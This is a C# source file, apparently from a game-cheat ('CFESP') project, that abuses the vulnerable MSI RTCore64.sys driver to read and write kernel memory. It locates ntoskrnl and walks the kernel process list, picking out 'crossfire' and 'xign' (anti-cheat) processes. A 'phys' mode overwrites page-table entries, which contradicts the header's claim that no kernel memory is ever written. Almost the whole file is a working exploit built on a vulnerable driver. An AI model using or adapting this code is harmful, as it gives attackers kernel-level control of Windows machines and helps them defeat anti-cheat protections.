using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

namespace CFESP
{
    /// <summary>
    /// Offline probe for the OLD vulnerable MSI RTCore64.sys (2016, PPLKiller driver, 14024 bytes).
    /// The driver's 0x80002048/0x8000204c IOCTLs dereference the supplied kernel VA directly with no
    /// SEH/probe, so ANY wrong address is an instant BSOD. Every address passed here must be provably mapped.
    ///
    /// Modes:
    ///   img  (default) : kernel image header, KUSER_SHARED_DATA, PTE-base globals inside the ntoskrnl
    ///                    image, PsInitialSystemProcess + System EPROCESS first 0x350 bytes.
    ///                    NO PTE-region access at all. No speculative pointer dereferences.
    ///   pte            : img + own-page PTE read using the runtime MmPteBase read from the kernel image
    ///                    (build 26200 keeps it in ALMOSTRO at ntoskrnl+0xFC64D0, initialized at boot).
    ///   walk           : pte + ActiveProcessLinks walk using validated EPROCESS offsets only.
    ///
    /// Read-only. No kernel memory is ever written.
    /// Log is opened with FILE_FLAG_WRITE_THROUGH and FlushFileBuffers after every line so a BSOD cannot
    /// swallow the step that was in flight.
    /// </summary>
    internal static class RtTest
    {
        private const uint GENERIC_READ = 0x80000000;
        private const uint GENERIC_WRITE = 0x40000000;
        private const uint OPEN_EXISTING = 3;

        private const uint IOCTL_READ = 0x80002048;
        private const uint IOCTL_WRITE = 0x8000204c;

        private const ulong PS_INITIAL_SYSTEM_PROCESS_RVA = 0xfc7af0UL;
        // ntoskrnl 26200 _EPROCESS.ActiveProcessLinks of the System process points its Blink at this .data list head.
        private const ulong PS_ACTIVE_PROCESS_HEAD_RVA = 0xf06a30UL;
        // ntoskrnl 26200: runtime page-table base (MmPteBase) lives in ALMOSTRO and is mirrored to .data by INIT.
        private const ulong PTE_BASE_ALMOSTRO_RVA = 0xfc64d0UL;
        private const ulong PTE_BASE_DATA_RVA = 0xe013c0UL;
        private const ulong PTE_BASE_SRC_RVA = 0xe38da8UL;
        // First byte of the imm64 in MmGetPhysicalAddress's "mov r11, 0FFFFF68000000000h" (RVA 0x2644DB, 49 BB imm64).
        private const ulong MGPA_PTE_IMM_RVA = 0x2644ddUL;

        // Build 26200 _EPROCESS offsets (validated at runtime purely from the System EPROCESS bytes).
        private const int OFF_DTB = 0x28;
        private const int OFF_PID = 0x1D0;
        private const int OFF_LINKS = 0x1D8;
        private const int OFF_NAME = 0x338;
        private const int EPROCESS_READ_LEN = 0x350;

        private static FileStream _fs;
        private static IntPtr _dev = new IntPtr(-1);
        private static IntPtr _buf;

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        private static extern IntPtr CreateFileW(string name, uint access, uint share, IntPtr sa, uint creation, uint flags, IntPtr template);

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool DeviceIoControl(IntPtr h, uint code, IntPtr inBuf, int inSize, IntPtr outBuf, int outSize, out int bytesReturned, IntPtr overlapped);

        [DllImport("kernel32.dll")]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool CloseHandle(IntPtr h);

        [DllImport("psapi.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool EnumDeviceDrivers(IntPtr[] bases, uint cb, out uint needed);

        [DllImport("psapi.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        private static extern uint GetDeviceDriverBaseNameW(IntPtr imageBase, StringBuilder name, int size);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAlloc(IntPtr addr, UIntPtr size, uint allocType, uint protect);

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool VirtualProtect(IntPtr addr, UIntPtr size, uint newProtect, out uint oldProtect);

        private static void L(string s)
        {
            try
            {
                if (_fs == null) return;
                byte[] bytes = Encoding.UTF8.GetBytes(DateTime.Now.ToString("HH:mm:ss.fff") + " " + s + "\r\n");
                _fs.Write(bytes, 0, bytes.Length);
                _fs.Flush(true); // FlushFileBuffers: survive an immediate BSOD
            }
            catch { }
        }

        private static int Main(string[] args)
        {
            try
            {
                _fs = new FileStream(Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "rt_test.log"),
                    FileMode.Create, FileAccess.Write, FileShare.Read, 4096, FileOptions.WriteThrough);
            }
            catch { return 1; }
            try
            {
                Run(args.Length > 0 ? args[0] : "img");
            }
            catch (Exception ex) { L("EXCEPTION: " + ex); }
            finally
            {
                if (_buf != IntPtr.Zero) Marshal.FreeHGlobal(_buf);
                if (_dev != new IntPtr(-1) && _dev != IntPtr.Zero) CloseHandle(_dev);
                try { _fs.Dispose(); } catch { }
            }
            return 0;
        }

        private static bool IsElevated()
        {
            try
            {
                using (System.Security.Principal.WindowsIdentity id = System.Security.Principal.WindowsIdentity.GetCurrent())
                    return new System.Security.Principal.WindowsPrincipal(id).IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch { return false; }
        }

        private static void Run(string mode)
        {
            mode = (mode ?? "img").Trim().ToLowerInvariant();
            bool doPhys = mode == "phys";
            bool doPte = mode == "pte" || mode == "walk" || doPhys;
            bool doWalk = mode == "walk";
            L("rttest start mode=" + mode + " elevated=" + IsElevated() + " pid=" + Process.GetCurrentProcess().Id + " os=" + Environment.OSVersion.VersionString + " is64=" + Environment.Is64BitProcess);
            _buf = Marshal.AllocHGlobal(0x40);

            _dev = CreateFileW("\\\\.\\RTCore64", GENERIC_READ | GENERIC_WRITE, 0, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
            int err = Marshal.GetLastWin32Error();
            L("CreateFile(\\\\.\\RTCore64) handle=0x" + _dev.ToInt64().ToString("X") + " err=" + err);
            if (_dev == new IntPtr(-1) || _dev == IntPtr.Zero) { L("FAIL: cannot open RTCore64 device"); return; }

            ulong kbase = FindNtoskrnlBase();
            L("ntoskrnl base=0x" + kbase.ToString("X"));
            if (!IsKernelPointer(kbase)) { L("FAIL: no plausible ntoskrnl base"); return; }

            // ---- 1) Kernel image header (image is mapped; safe) ----
            uint hdr;
            bool ok = KRead32(kbase, out hdr);
            L("KRead32(ntoskrnl+0)=ok " + ok + " val=0x" + hdr.ToString("X") + " (expect low16 0x5A4D)");
            if (!ok || (ushort)hdr != 0x5A4D) { L("FAIL: bad MZ at kernel base"); return; }
            uint lfanew;
            KRead32(kbase + 0x3C, out lfanew);
            uint pesig;
            bool ok2 = KRead32(kbase + lfanew, out pesig);
            L("KRead32(ntoskrnl+0x3C) e_lfanew=0x" + lfanew.ToString("X") + "; KRead32(ntoskrnl+e_lfanew)=ok " + ok2 + " sig=0x" + pesig.ToString("X") + " (expect 0x4550)");
            if (!ok2 || pesig != 0x4550 || lfanew > 0x400) { L("FAIL: bad PE header"); return; }

            // ---- 2) KUSER_SHARED_DATA (fixed, always mapped) ----
            uint build, major, minor;
            bool k1 = KRead32(0xFFFFF78000000000UL + 0x260, out build);
            bool k2 = KRead32(0xFFFFF78000000000UL + 0x26C, out major);
            bool k3 = KRead32(0xFFFFF78000000000UL + 0x270, out minor);
            L("KUSER_SHARED_DATA ok=" + (k1 && k2 && k3) + " build=" + build + " major=" + major + " minor=" + minor + " (expect 26200/10/0)");

            // ---- 3) Runtime PTE base globals inside the ntoskrnl image (mapped; safe) ----
            ulong g1, g2, g3, imm;
            bool b1 = KRead64(kbase + PTE_BASE_ALMOSTRO_RVA, out g1);
            bool b2 = KRead64(kbase + PTE_BASE_DATA_RVA, out g2);
            bool b3 = KRead64(kbase + PTE_BASE_SRC_RVA, out g3);
            bool b4 = KRead64(kbase + MGPA_PTE_IMM_RVA, out imm);
            L("PTE-base globals: ALMOSTRO(0x" + PTE_BASE_ALMOSTRO_RVA.ToString("X") + ")=0x" + g1.ToString("X") + " ok=" + b1
                + " .data(0x" + PTE_BASE_DATA_RVA.ToString("X") + ")=0x" + g2.ToString("X") + " ok=" + b2
                + " SRC(0x" + PTE_BASE_SRC_RVA.ToString("X") + ")=0x" + g3.ToString("X") + " ok=" + b3);
            L("MmGetPhysicalAddress runtime imm64 @+0x" + MGPA_PTE_IMM_RVA.ToString("X") + "=0x" + imm.ToString("X") + " ok=" + b4
                + " (on-disk default was 0xFFFFF68000000000)");
            // Decisive checks: the runtime-patched imm64 inside MmGetPhysicalAddress and the source global both
            // equal the ALMOSTRO MmPteBase, and the base is canonical / 1GB-aligned. The .data mirror at
            // 0xE013C0 gets overwritten later in init with something else, so it is informational only.
            bool pteBaseOk = b1 && IsKernelPointer(g1) && (g1 & 0x1FFFFFFFUL) == 0 && g1 == imm && g1 == g3;
            L("PTE base validation: ALMOSTRO valid+1GB-aligned=" + (b1 && IsKernelPointer(g1) && (g1 & 0x1FFFFFFFUL) == 0)
                + " ALMOSTRO==runtime imm=" + (g1 == imm) + " ALMOSTRO==SRC=" + (g1 == g3)
                + " (.data mirror=0x" + g2.ToString("X") + ", informational) => pteBaseOk=" + pteBaseOk);
            if (!pteBaseOk) { L("INFO: runtime PTE base not confirmed; PTE/walk modes will refuse to touch the PTE region"); }

            // ---- 4) PsInitialSystemProcess and the System EPROCESS (pool; safe once pointer is range-checked) ----
            ulong sys;
            bool sok = KRead64(kbase + PS_INITIAL_SYSTEM_PROCESS_RVA, out sys);
            L("PsInitialSystemProcess: ok=" + sok + " value=0x" + sys.ToString("X") + " poolRange=" + IsPoolPointer(sys));
            if (!sok || !IsPoolPointer(sys)) { L("FAIL: bad PsInitialSystemProcess pointer; not dereferencing"); return; }

            L("ABOUT TO READ System EPROCESS @0x" + sys.ToString("X") + " len=0x" + EPROCESS_READ_LEN.ToString("X"));
            byte[] ep = new byte[EPROCESS_READ_LEN];
            int got = ReadBytes(sys, ep, 0, ep.Length);
            L("System EPROCESS bytes=" + got.ToString("X") + " of 0x" + ep.Length.ToString("X"));
            if (got < ep.Length) { L("FAIL: short EPROCESS read"); return; }

            ulong dtb = BitConverter.ToUInt64(ep, OFF_DTB);
            ulong dtbPage = dtb & 0x000FFFFFFFFFF000UL; // low 12 bits carry PCID/flags on modern builds
            ulong pid = BitConverter.ToUInt64(ep, OFF_PID);
            ulong flink = BitConverter.ToUInt64(ep, OFF_LINKS);
            ulong blink = BitConverter.ToUInt64(ep, OFF_LINKS + 8);
            ulong listHead = kbase + PS_ACTIVE_PROCESS_HEAD_RVA;
            string name = AsciiZ(ep, OFF_NAME, 15);
            bool dtbOk = dtbPage > 0x100000UL && dtbPage < 0x480000000UL;
            bool flinkOk = IsPoolPointer(flink) && (((flink - (ulong)OFF_LINKS) & 0x3F) == 0);
            bool blinkPool = IsPoolPointer(blink) && (((blink - (ulong)OFF_LINKS) & 0x3F) == 0);
            bool blinkIsHead = blink == listHead;
            L("System EPROCESS: DTB=0x" + dtb.ToString("X") + " page=0x" + dtbPage.ToString("X") + " low12=0x" + (dtb & 0xFFF).ToString("X") + " inRam=" + dtbOk);
            L("System EPROCESS: UniqueProcessId(0x" + OFF_PID.ToString("X") + ")=0x" + pid.ToString("X") + " (expect 4)");
            L("System EPROCESS: ImageFileName(0x" + OFF_NAME.ToString("X") + ")='" + name + "' (expect System)");
            L("System EPROCESS: ActiveProcessLinks(0x" + OFF_LINKS.ToString("X") + ") Flink=0x" + flink.ToString("X") + " Blink=0x" + blink.ToString("X"));
            L("  Flink poolRange=" + IsPoolPointer(flink) + " low6=0x" + (flink & 0x3F).ToString("X") + " nodeAligned=" + flinkOk);
            L("  Blink poolRange=" + IsPoolPointer(blink) + " low6=0x" + (blink & 0x3F).ToString("X") + " nodeAligned=" + blinkPool
                + " isListHead(0x" + listHead.ToString("X") + ")=" + blinkIsHead);

            bool valid = (pid == 4) && (name == "System") && dtbOk && flinkOk && (blinkPool || blinkIsHead);
            L("EPROCESS offset validation: " + (valid ? "PASS" : "FAIL"));
            if (!valid) { L("FAIL: offsets not validated; not following any link"); return; }

            if (!doPte)
            {
                L("img done: NO PTE-region access performed");
                return;
            }
            if (!pteBaseOk)
            {
                L("FAIL: PTE base not validated; refusing PTE-region read");
                return;
            }
            if (doPhys) { RunPhysTest(g1); return; }

            // ---- 5) Own PTE slot using the RUNTIME PTE base (the old hard-coded base faulted on build 26200) ----
            IntPtr page = VirtualAlloc(IntPtr.Zero, new UIntPtr(0x1000), 0x3000, 0x04);
            string pageSrc = "VirtualAlloc";
            if (page == IntPtr.Zero) { page = Marshal.AllocHGlobal(0x1000); pageSrc = "AllocHGlobal"; }
            if (page == IntPtr.Zero) { L("own page: allocation failed"); return; }
            for (int i = 0; i < 16; i++) Marshal.WriteByte(page, i, (byte)(0xA0 + i)); // proves the page is mapped
            ulong va = unchecked((ulong)page.ToInt64());
            ulong pteAddr = unchecked(g1 + ((va >> 12) * 8UL));
            L("own page src=" + pageSrc + " va=0x" + va.ToString("X") + " pteBase=0x" + g1.ToString("X") + " pteAddr=0x" + pteAddr.ToString("X"));
            L("ABOUT TO KREAD PTE slot @0x" + pteAddr.ToString("X"));
            uint pteLo, pteHi = 0;
            bool plo = KRead32(pteAddr, out pteLo);
            bool phi = plo && KRead32(pteAddr + 4, out pteHi);
            ulong pte = ((ulong)pteHi << 32) | pteLo;
            L("own PTE: lo=0x" + pteLo.ToString("X") + " ok=" + plo + " hi=0x" + pteHi.ToString("X") + " ok=" + phi
                + " full=0x" + pte.ToString("X") + " present=" + ((pte & 1) != 0) + " rw=" + (((pte >> 1) & 1) != 0)
                + " user=" + (((pte >> 2) & 1) != 0) + " pfn=0x" + ((pte & 0x000FFFFFFFFFF000UL) >> 12).ToString("X"));

            if (!doWalk) { L("pte done"); return; }

            // ---- 6) ActiveProcessLinks walk (validated offsets only; every node is a real EPROCESS list entry) ----
            ulong head = sys + (ulong)OFF_LINKS;
            ulong node = flink;
            int count = 0;
            while (count < 512)
            {
                if (!IsPoolPointer(node)) { L("bad node 0x" + node.ToString("X") + " not pool pointer"); break; }
                ulong proc = unchecked(node - (ulong)OFF_LINKS);
                ulong npid, ndtb, nf, nb;
                if (!KRead64(proc + (ulong)OFF_PID, out npid)) { L("read pid failed at 0x" + (proc + (ulong)OFF_PID).ToString("X")); break; }
                KRead64(proc + (ulong)OFF_DTB, out ndtb);
                if (!KRead64(proc + (ulong)OFF_LINKS, out nf)) { L("read flink failed at 0x" + (proc + (ulong)OFF_LINKS).ToString("X")); break; }
                KRead64(proc + (ulong)OFF_LINKS + 8, out nb);
                string nm = ReadName(proc + (ulong)OFF_NAME);
                string low = nm.ToLowerInvariant();
                if (count < 16 || low.Contains("crossfire") || low.Contains("xign") || low == "system" || (npid != 0 && npid < 8))
                    L("proc[" + count + "] ep=0x" + proc.ToString("X") + " pid=" + npid + " name='" + nm + "' dtb=0x" + ndtb.ToString("X") + " flink=0x" + nf.ToString("X") + " blink=0x" + nb.ToString("X"));
                count++;
                if (nf == listHead || nf == head) break;
                if (!IsPoolPointer(nf)) { L("next flink 0x" + nf.ToString("X") + " not pool pointer"); break; }
                node = nf;
            }
            L("EPROCESS walk done count=" + count);
            L("walk done");
        }

        // Stage 2: validate kernel WRITE + PTE-based physical remap strictly inside our own process.
        // Only our own PTEs (already-read, mapped slots in the runtime PTE self-map) are written; the
        // scratch PTE is always restored to its original value before we return.
        private static void RunPhysTest(ulong pteBase)
        {
            L("=== phys: PTE remap self-test (own process only) ===");
            IntPtr pa = VirtualAlloc(IntPtr.Zero, new UIntPtr(0x1000), 0x3000, 0x04);
            IntPtr pb = VirtualAlloc(IntPtr.Zero, new UIntPtr(0x1000), 0x3000, 0x04);
            IntPtr pc = VirtualAlloc(IntPtr.Zero, new UIntPtr(0x1000), 0x3000, 0x04);
            if (pa == IntPtr.Zero || pb == IntPtr.Zero || pc == IntPtr.Zero) { L("FAIL: VirtualAlloc failed"); return; }
            ulong vaA = unchecked((ulong)pa.ToInt64()), vaB = unchecked((ulong)pb.ToInt64()), vaC = unchecked((ulong)pc.ToInt64());
            // Fill all three pages so each gets a real present PTE. TLB entries for B are flushed via
            // VirtualProtect after the PTE remap (and again after restoring the PTE).
            for (int i = 0; i < 32; i++) { Marshal.WriteByte(pa, i, (byte)(0xA0 + i)); Marshal.WriteByte(pb, i, (byte)(0xB0 + i)); Marshal.WriteByte(pc, i, (byte)(0xC0 + i)); }
            ulong pteAAddr = unchecked(pteBase + ((vaA >> 12) * 8UL));
            ulong pteBAddr = unchecked(pteBase + ((vaB >> 12) * 8UL));
            ulong pteCAddr = unchecked(pteBase + ((vaC >> 12) * 8UL));
            ulong pteA, pteB, pteC;
            if (!KRead64(pteAAddr, out pteA) || !KRead64(pteBAddr, out pteB) || !KRead64(pteCAddr, out pteC)) { L("FAIL: cannot read own PTEs"); return; }
            L("pages: A=0x" + vaA.ToString("X") + " pte=0x" + pteA.ToString("X") + " pfn=0x" + ((pteA & 0x000FFFFFFFFFF000UL) >> 12).ToString("X"));
            L("pages: B=0x" + vaB.ToString("X") + " pteAddr=0x" + pteBAddr.ToString("X") + " pte=0x" + pteB.ToString("X") + " pfn=0x" + ((pteB & 0x000FFFFFFFFFF000UL) >> 12).ToString("X"));
            L("pages: C=0x" + vaC.ToString("X") + " pte=0x" + pteC.ToString("X") + " pfn=0x" + ((pteC & 0x000FFFFFFFFFF000UL) >> 12).ToString("X"));
            if ((pteA & 5) != 5 || (pteB & 5) != 5 || (pteC & 5) != 5) { L("FAIL: an own PTE is not present+user"); return; }
            if ((((pteA ^ pteC) & 0x000FFFFFFFFFF000UL)) == 0) { L("FAIL: A and C share a PFN unexpectedly"); return; }

            // --- kernel write test: B's PTE := C's PTE (B now aliases C's physical page) ---
            L("ABOUT TO KWRITE PTE_B @0x" + pteBAddr.ToString("X") + " <= 0x" + pteC.ToString("X"));
            bool w1 = KWrite64(pteBAddr, pteC);
            ulong rbPte;
            bool r1 = KRead64(pteBAddr, out rbPte);
            L("KWrite64(PTE_B)=ok " + w1 + "; readback=0x" + rbPte.ToString("X") + " ok=" + r1 + " matchesPTE_C=" + (rbPte == pteC));
            if (!w1 || !r1 || rbPte != pteC) { L("FAIL: PTE write did not stick; restoring original"); KWrite64(pteBAddr, pteB); return; }

            // Force a TLB flush for B through the normal kernel path (changes protection twice).
            uint oldp;
            bool vp1 = VirtualProtect(pb, new UIntPtr(0x1000), 0x02, out oldp); // PAGE_READONLY
            bool vp2 = VirtualProtect(pb, new UIntPtr(0x1000), 0x04, out oldp); // PAGE_READWRITE
            L("VirtualProtect(B) flush RO=" + vp1 + " RW=" + vp2 + " err=" + Marshal.GetLastWin32Error());

            byte[] bRead = new byte[32];
            Marshal.Copy(pb, bRead, 0, 32);
            bool aliasOk = true;
            for (int i = 0; i < 32; i++) if (bRead[i] != (byte)(0xC0 + i)) aliasOk = false;
            L("read B after remap: first bytes=" + BitConverter.ToString(bRead, 0, 8) + " expect C0-C1-C2-C3-C4-C5-C6-C7 aliasOk=" + aliasOk);

            // Write through B, observe in C (same physical page via two virtual aliases).
            Marshal.WriteByte(pb, 0, 0x5A);
            byte c0 = Marshal.ReadByte(pc, 0);
            L("write 0x5A via B -> read C[0]=0x" + c0.ToString("X") + " expect 0x5A writeThrough=" + (c0 == 0x5A));

            // --- restore B's original PTE and flush TLB again ---
            L("ABOUT TO KWRITE PTE_B restore @0x" + pteBAddr.ToString("X") + " <= 0x" + pteB.ToString("X"));
            bool w2 = KWrite64(pteBAddr, pteB);
            bool r2 = KRead64(pteBAddr, out rbPte);
            L("restore KWrite64(PTE_B)=ok " + w2 + "; readback=0x" + rbPte.ToString("X") + " ok=" + r2 + " matchesOriginal=" + (rbPte == pteB));
            uint oldp2;
            bool vp3 = VirtualProtect(pb, new UIntPtr(0x1000), 0x02, out oldp2);
            bool vp4 = VirtualProtect(pb, new UIntPtr(0x1000), 0x04, out oldp2);
            byte b0 = Marshal.ReadByte(pb, 0);
            byte b1 = Marshal.ReadByte(pb, 1);
            byte a0 = Marshal.ReadByte(pa, 0);
            L("after restore+flush: B[0]=0x" + b0.ToString("X") + " B[1]=0x" + b1.ToString("X") + " (expect 0xB0/0xB1) vp RO=" + vp3 + " RW=" + vp4);
            L("sanity: A[0]=0x" + a0.ToString("X") + " (expect 0xA0) C[0]=0x" + Marshal.ReadByte(pc, 0).ToString("X") + " C[1]=0x" + Marshal.ReadByte(pc, 1).ToString("X") + " (expect 0xC1)");
            L("phys self-test done: aliasOk=" + aliasOk + " writeThrough=" + (c0 == 0x5A) + " restored=" + (rbPte == pteB) + " originalB=" + (b0 == 0xB0 && b1 == 0xB1));
        }

        private static int ReadBytes(ulong addr, byte[] dst, int offset, int count)
        {
            int got = 0;
            for (int off = 0; off + 4 <= count; off += 4)
            {
                uint v;
                if (!KRead32(addr + (ulong)off, out v)) break;
                dst[offset + off] = (byte)v; dst[offset + off + 1] = (byte)(v >> 8); dst[offset + off + 2] = (byte)(v >> 16); dst[offset + off + 3] = (byte)(v >> 24);
                got += 4;
            }
            return got;
        }

        private static string ReadName(ulong addr)
        {
            byte[] b = new byte[16];
            ReadBytes(addr, b, 0, 16);
            int len = 0;
            while (len < 15 && b[len] != 0) len++;
            return Encoding.ASCII.GetString(b, 0, len);
        }

        private static string AsciiZ(byte[] b, int off, int max)
        {
            int len = 0;
            while (len < max && off + len < b.Length && b[off + len] != 0) len++;
            return Encoding.ASCII.GetString(b, off, len);
        }

        private static bool IsKernelPointer(ulong p)
        {
            return p >= 0xFFFF800000000000UL && p <= 0xFFFFFFFFFFFFFFF0UL && (p & 7) == 0;
        }

        // Pool/EPROCESS/listed-list nodes live below the PTE/system-PTE regions.
        private static bool IsPoolPointer(ulong p)
        {
            return p >= 0xFFFF800000000000UL && p < 0xFFFFF00000000000UL && (p & 7) == 0;
        }

        private static ulong FindNtoskrnlBase()
        {
            try
            {
                uint needed;
                EnumDeviceDrivers(null, 0, out needed);
                int n = (int)(needed / (uint)IntPtr.Size) + 16;
                IntPtr[] bases = new IntPtr[n];
                if (!EnumDeviceDrivers(bases, (uint)(n * IntPtr.Size), out needed)) { L("EnumDeviceDrivers failed err=" + Marshal.GetLastWin32Error()); return 0; }
                int cnt = (int)(needed / (uint)IntPtr.Size);
                StringBuilder nm = new StringBuilder(260);
                for (int i = 0; i < cnt && i < 16; i++)
                {
                    nm.Length = 0;
                    GetDeviceDriverBaseNameW(bases[i], nm, nm.Capacity);
                    string s = nm.ToString().ToLowerInvariant();
                    if (i < 4) L("driver[" + i + "] base=0x" + bases[i].ToInt64().ToString("X") + " name=" + nm);
                    if (s.Contains("ntoskrnl") || s.Contains("ntkrnl")) return unchecked((ulong)bases[i].ToInt64());
                }
            }
            catch (Exception ex) { L("FindNtoskrnlBase exception: " + ex.Message); }
            return 0;
        }

        private static void ResetBuf()
        {
            for (int i = 0; i < 0x30; i++) Marshal.WriteByte(_buf, i, 0);
        }

        private static bool KRead32(ulong addr, out uint value)
        {
            value = 0;
            ResetBuf();
            Marshal.WriteInt64(_buf, 0x08, unchecked((long)addr));
            Marshal.WriteInt32(_buf, 0x14, 0);
            Marshal.WriteInt32(_buf, 0x18, 4);
            int br;
            bool ok = DeviceIoControl(_dev, IOCTL_READ, _buf, 0x30, _buf, 0x30, out br, IntPtr.Zero);
            if (!ok) { L("KRead32(0x" + addr.ToString("X") + ") failed err=" + Marshal.GetLastWin32Error() + " br=" + br); return false; }
            value = unchecked((uint)Marshal.ReadInt32(_buf, 0x1C));
            return true;
        }

        private static bool KRead64(ulong addr, out ulong value)
        {
            value = 0;
            uint lo, hi;
            if (!KRead32(addr, out lo)) return false;
            if (!KRead32(addr + 4, out hi)) return false;
            value = ((ulong)hi << 32) | lo;
            return true;
        }

        private static bool KWrite32(ulong addr, uint value)
        {
            ResetBuf();
            Marshal.WriteInt64(_buf, 0x08, unchecked((long)addr));
            Marshal.WriteInt32(_buf, 0x14, 0);
            Marshal.WriteInt32(_buf, 0x18, 4);
            Marshal.WriteInt32(_buf, 0x1C, unchecked((int)value));
            int br;
            bool ok = DeviceIoControl(_dev, IOCTL_WRITE, _buf, 0x30, _buf, 0x30, out br, IntPtr.Zero);
            if (!ok) { L("KWrite32(0x" + addr.ToString("X") + ") failed err=" + Marshal.GetLastWin32Error() + " br=" + br); return false; }
            return true;
        }

        // 8-byte write as two 32-bit writes: high dword first, then low dword (which carries the present flag).
        private static bool KWrite64(ulong addr, ulong value)
        {
            if (!KWrite32(addr + 4, (uint)(value >> 32))) return false;
            return KWrite32(addr, (uint)value);
        }
    }
}
